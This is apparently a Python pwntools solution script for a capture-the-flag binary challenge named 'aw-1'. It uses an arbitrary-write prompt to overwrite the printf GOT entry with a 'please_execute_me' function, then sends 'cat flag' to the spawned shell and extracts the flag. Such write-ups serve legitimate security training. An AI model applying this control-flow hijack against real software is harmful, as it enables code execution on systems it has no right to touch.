from pwn import *
import re

elf = ELF('aw-1')
io = elf.process()

# GOT entry for printf, the address to write to
printf_got = elf.got['printf']

# address being written
please_execute_me = elf.symbols['please_execute_me']

io.sendlineafter(b"bytes)?", b"8") # size
io.sendlineafter(b"0xffffde01)?", hex(printf_got).encode()) # destination
io.sendlineafter(b"input", p64(please_execute_me)) # input

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
